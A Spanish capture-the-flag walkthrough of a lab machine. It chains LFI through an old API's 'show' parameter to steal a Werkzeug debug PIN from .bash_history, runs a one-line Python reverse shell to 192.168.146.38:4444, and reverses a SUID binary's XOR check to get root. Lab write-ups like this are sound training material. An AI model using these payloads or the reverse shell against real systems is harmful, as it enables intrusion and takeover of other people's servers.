## Resumen

Es una máquina de dificultad fácil en la que hay que enumerar dos servicios web (Apache y una API en Flask/Werkzeug), explotar un parámetro vulnerable a LFI para robar el PIN de la consola de depuración de Werkzeug y conseguir RCE, y finalmente escalar privilegios mediante ingeniería inversa de un binario SUID.

Empiezo con un ping para saber el SO.

`ping -c 1 <vmip>`

```
64 bytes from <vmip>: icmp_seq=1 ttl=62 time=48.6 ms
```

Con esto sé que la máquina es Linux.

Prosigo con nmap escaneando los puertos abiertos.

`nmap -sVC -p- --min-rate 5000 <vmip> -oG nmap`

```
Host is up (0.047s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 44:0e:60:ab:1e:86:5b:44:28:51:db:3f:9b:12:21:77 (RSA)
|   256 59:2f:70:76:9f:65:ab:dc:0c:7d:c1:a2:a3:4d:e6:40 (ECDSA)
|_  256 10:9f:0b:dd:d6:4d:c7:7a:3d:ff:52:42:1d:29:6e:ba (ED25519)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
5000/tcp open  http    Werkzeug httpd 0.14.1 (Python 3.6.9)
|_http-server-header: Werkzeug/0.14.1 Python/3.6.9
|_http-title: Home
| http-robots.txt: 1 disallowed entry 
|_/api </p> 
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Puertos encontrados: `22/ssh`, `5000/Werkzeug`, `80/Apache`.

A falta de credenciales, empezaré por el Apache y, si es necesario, pivotaré hacia el Werkzeug.

## Análisis puerto 80

Empiezo entrando para ver qué contiene la página.

![web](<Imagenes/web.png>)

Veo que es una web sencilla, así que empiezo el escaneo con gobuster.

`gobuster dir -u http://<vmip> -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt`

```
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://<vmip>
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
images               (Status: 301) [Size: 315] [--> http://<vmip>/images/]
assets               (Status: 301) [Size: 315] [--> http://<vmip>/assets/]
javascript           (Status: 301) [Size: 319] [--> http://<vmip>/javascript/]
```

Veo un subdirectorio interesante llamado `/assets`; dentro hay una carpeta llamada `/js` y un archivo llamado `api.js`.

```js
function getAPIURL() {
    var str = window.location.hostname;
    str = str + ":5000"
    return str;
}

async function getUsers() {
    var u = getAPIURL();
    let url = 'http://' + u + '/api/v2/resources/books/random4';
    try {
        let res = await fetch(url);
        return await res.json();
    } catch (error) {
        console.log(error);
    }
}

async function renderUsers() {
    let users = await getUsers();
    let html = '';
    users.forEach(user => {
        let htmlSegment = `<div class="user">
            <h2>Title : ${user.title}</h2> <br>
            <h3>First Sentence : </h3> <br>
            <h4>${user.first_sentence}</h4><br>
            <h1>Author: ${user.author} </h1> <br> <br>        
        </div>`;

        html += htmlSegment;
    });
   
    let container = document.getElementById("respons");
    container.innerHTML = html;
}
renderUsers();
// the previous version of the api had a parameter which led to local file inclusion vulnerability, glad we now have the new version which is secure.
```

 

Aquí puedo ver el funcionamiento de la API: coge el hostname de la página y le añade el puerto 5000, que ya habíamos visto que correspondía al Werkzeug, así que probablemente sea la API. Luego monta la URL `http://<host>:5000/api/v2/resources/books/random4`, hace un fetch y devuelve el JSON; si falla, solo escribe el error en la consola.

Con el comentario del final podemos saber que antes había un v1 vulnerable a LFI así que pivoto al Werkzeug para probar si sigue activa la version.

## Análisis puerto 5000

Empiezo entrando a la web para ver qué tiene:

```
<title>Home</title> <h1>Foxy REST API v2.0</h1>
<p>This is a REST API for science fiction novels.</p>
```

Confirma que es una REST API. Sigo enumerando con gobuster.

`gobuster dir -u http://<vmip>:5000 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt`

```
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://<vmip>:5000
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
api                  (Status: 200) [Size: 825]
console              (Status: 200) [Size: 1985]
```

Salen 2 subdirectorios, `/api` y `/console`. Entro a `/console` y veo que está protegida por PIN, así que de momento sigo con `/api`.

Entro a la API:

```
<title>API Documentation</title> 
<h1>API Documentation</h1> 
<h3>Since every good API has a documentation we have one as well!</h3> 
<h2>The various routes this API currently provides are:</h2>
<br> 
<p>/api/v2/resources/books/all (Retrieve all books and get the output in a json format)</p>
<p>/api/v2/resources/books/random4 (Retrieve 4 random records)</p>
<p>/api/v2/resources/books?id=1 (Search by a specific parameter, id parameter)</p>
<p>/api/v2/resources/books?author=J.K. Rowling (Search by a specific parameter, this query will return all the books with author=J.K. Rowling)</p>
<p>/api/v2/resources/books?published=1993 (This query will return all the books published in the year 1993)</p>
<p>/api/v2/resources/books?author=J.K. Rowling&published=2003 (Search by a combination of 2 or more parameters)</p>
```

Veo los parámetros para sacar datos de la API. El `/v2` confirma que probablemente todavia se pueda usar la `/v1`.

Ya que tenemos los parámetros que podemos usar en la `/v2` fuzzeo los parámetros pero de la `/v1` a ver si hay alguno inusual.

`wfuzz -w /usr/share/wordlists/dirb/common.txt --hc=404 "http://<vmip>:5000/api/v1/resources/books?FUZZ=/etc/passwd"`

La idea es fuzzear el _nombre_ del parámetro usando `/etc/passwd` para ver que parámetro es vulnerable a LFI ya que los demás se comportaran diferentes.

```
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://<vmip>:5000/api/v1/resources/books?FUZZ=/etc/passwd
Total requests: 4614

=====================================================================
ID           Response   Lines    Word       Chars       Payload                                                                                              
=====================================================================

000000517:   200        1 L      1 W        3 Ch        "author"                                                                                             
000001964:   200        1 L      1 W        3 Ch        "id"                                                                                                 
000003215:   200        1 L      1 W        3 Ch        "published"                                                                                          
000003645:   200        30 L     38 W       1555 Ch     "show"                                                                                               

Total time: 45.06851
Processed Requests: 4614
Filtered Requests: 4610
Requests/sec.: 102.3774
```

Con esto parece que hay un parámetro vulnerable, `show`, ya que su respuesta difiere claramente en tamaño del resto. Lo pruebo.

Empiezo sacando la primera flag.

`http://<vmip>:5000/api/v1/resources/books?show=/home/sid/user.txt`

`4ea65eb80ed441adb68246******`

Sigo sacando el historial de bash para ver si tiene el PIN de la consola guardado.

`http://<vmip>:5000/api/v1/resources/books?show=/home/sid/.bash_history`

```
cd /home/sid
whoami
export WERKZEUG_DEBUG_PIN=***-***-***
echo $WERKZEUG_DEBUG_PIN
python3 /home/sid/api.py
ls
exit
```

Con esto consigo el PIN de la consola de depuración de Werkzeug que se accede en `/console`. Y en este caso como tenemos el pin es vulnerable a RCE.

## Explotación

Entro en `http://<vmip>:5000/console`, introduzco el PIN recién obtenido y accedo a la consola interactiva. Desde ahí intento poner una revshell en Python para conseguir el acceso inicial.

Empiezo poniendo el listener:

`nc -lvnp 4444`

Sigo ejecutando la revshell desde la consola de Werkzeug:

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.146.38",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])
```

## Escalada de privilegios

Una vez mandada la revshell, consigo el acceso inicial como el usuario `sid`.

```
$ id
uid=1000(sid) gid=1000(sid) groups=1000(sid)
```

Empiezo estabilizando la shell.

```
script /dev/null -c bash 
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
export SHELL=bash
```

Encuentro un binario `setuid` y `setgid` de root en `/home/sid/try-harder`.

Lo exfiltro a mi máquina para poder analizarlo con calma.

Empiezo levantando un servidor Python en la máquina víctima.

`python3 -m http.server 8000`

Me descargo el binario desde la máquina atacante:

`wget http://<vmip>:8000/try-harder`

Empiezo desensamblando el binario con `objdump`.

`objdump -d -M intel try-harder`

```
7c1: mov edi,0x0
7c6: call setuid@plt       

7cb: mov DWORD PTR [rbp-0x10],0x5db3  

7d9: call puts@plt          

7f1: call __isoc99_scanf@plt  

7f6: mov eax,[rbp-0x14]    
7f9: xor eax,0x1116         
7fe: mov [rbp-0xc],eax     

801: mov eax,[rbp-0x10]     
804: xor [rbp-0xc],eax    

807: cmp DWORD PTR [rbp-0xc],0x5dcd21f4 
80e: jne 823               
810: call system@plt         
```

El programa hace `setuid(0)` al principio (para poder dar privilegios de root más adelante), guarda la constante `0x5db3` en una variable local, y con `scanf` pide un número entero por teclado. Ese número se somete a dos XOR consecutivos (contra `0x1116` y contra el valor guardado, `0x5db3`) y el resultado se compara con `0x5dcd21f4`. Si coincide, llama a `system()`, probablemente para lanzar una shell como root.

Con los números que salen, hago un script de Python para sacar el número mágico, deshaciendo los dos XOR:

```python
x = 0x5dcd21f4 ^ 0x1116 ^ 0x5db3
print(x)
```

`1573743953`

Ejecuto el binario en la máquina atacante:

`./try-harder`

Y, después de introducir el número mágico, consigo acceso como root y leo la flag en `/root/root.txt`.

```
cat root.txt
e29b05fba5b2a7e69c24a******
```

Doy por terminada la máquina.

## Flujo de ataque

1. **Enumeración:** Encontramos los puertos `22/ssh`, `80/Apache` y `5000/Werkzeug`.
2. **Análisis puerto 80:** Con gobuster se encuentra el subdirectorio `/assets`, dentro la carpeta `/js` y el archivo `api.js`, que explica el funcionamiento de la API y revela, en un comentario, que la v1 tuvo un parámetro vulnerable a LFI.
3. **Análisis puerto 5000:** Se confirma que la API v1 sigue activa y, mediante fuzzing de parámetros, se encuentra el parámetro `show`, vulnerable a LFI, con el que se obtiene el PIN de la consola de depuración de Werkzeug desde el `.bash_history`.
4. **Explotación:** Se usa el PIN para acceder a la consola de Werkzeug y se envía una revshell en Python, consiguiendo acceso como `sid`.
5. **Escalada de privilegios:** Se exfiltra un binario SUID de root encontrado en el home del usuario inicial; al desensamblarlo se extrae la lógica de validación (dos XOR y una comparación) y se calcula el número mágico que, al introducirlo, concede una shell como root.